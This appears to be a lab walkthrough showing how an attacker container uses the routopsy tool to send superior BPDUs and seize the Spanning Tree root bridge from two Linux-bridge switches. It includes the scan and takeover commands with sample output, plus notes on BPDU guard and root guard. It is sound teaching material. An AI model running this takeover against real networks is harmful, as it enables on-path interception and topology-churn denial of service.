# STP root-takeover lab — walkthrough

Spanning Tree elects one **root bridge** for a switched topology by comparing
Bridge IDs (2-byte priority + 6-byte MAC); the lowest wins and all forwarding
bends toward it. The election trusts any BPDU it hears — so an attacker who
emits a *superior* BPDU becomes the root bridge and reshapes the segment. This
lab stands up two STP switches and an attacker foothold and proves the takeover
with routopsy's `--stp-takeover`.

```
      attacker (routopsy)                      host2 192.168.50.11
          | eth1                                   eth1 |
         sw1  ============ trunk (STP) ============  sw2
     prio 32768  eth1                          eth1  prio 28672  <-- legit root
      br0 (stp)  eth2                          eth2  br0 (stp)
          |                                          |
      attacker foothold                          host behind sw2
```

The "switches" are plain **Linux kernel bridges** with `stp_state 1` — classic
802.1D, so routopsy's default Configuration BPDU is exactly what they process.
sw2 ships the lower priority (28672) so it is the legitimate root to start.

## Deploy

```bash
# build the routopsy image first (the attacker node uses it):
docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
./deploy.sh
```

## 1. Confirm the starting tree

Both switches should cite **sw2** (priority `7000` hex = 28672) as root:

```bash
sudo docker exec clab-routopsystp-sw1 cat /sys/class/net/br0/bridge/root_id
sudo docker exec clab-routopsystp-sw2 cat /sys/class/net/br0/bridge/root_id
# -> 7000.<sw2-mac> on both
```

## 2. Recon from the attacker foothold

```bash
sudo docker exec clab-routopsystp-attacker routopsy --stp-scan --interface eth1 --scan-timeout 8
```

routopsy reports the current root bridge, every bridge it hears, and whether a
priority-0 Bridge ID would win the election.

## 3. Take over the root

```bash
sudo docker exec clab-routopsystp-attacker routopsy --stp-takeover --interface eth1 --scan-timeout 20
```

```
[-]Current root bridge: 28672/b6:8a:21:d9:f1:fe
[-]Claiming root as 0/ae:aa:11:5f:cd:1f for 20s (802.1D BPDU every 2s)...
[+]Sent N superior BPDU(s).
[+]Takeover LIKELY succeeded. No competing BPDUs remain ...
```

Passive verification from the attacker's port is inherently limited: once we win,
the victim makes our port its **root port** and stops sending BPDUs toward us —
so success shows up as *silence*, not a BPDU naming us. Confirm out of band:

## 4. Confirm the re-root

```bash
sudo docker exec clab-routopsystp-sw1 cat /sys/class/net/br0/bridge/root_id
sudo docker exec clab-routopsystp-sw2 cat /sys/class/net/br0/bridge/root_id
# -> 0000.<attacker-mac> on BOTH switches
```

Both switches now treat the attacker as the root bridge — the whole segment has
re-rooted. On a two-port foothold this is the lever for an on-path position;
even here it is a potent topology-churn DoS.

## Defences

Real switches blunt this with **BPDU guard** (err-disable a port that ever emits
a BPDU — access ports should never speak STP) and **root guard** (ignore
superior BPDUs on ports that must not become the root path). routopsy's
`--stp-takeover` reports the `blocked` / err-disabled cases so you can tell a
guarded port from a successful takeover.

## Tear down

```bash
./destroy.sh
```
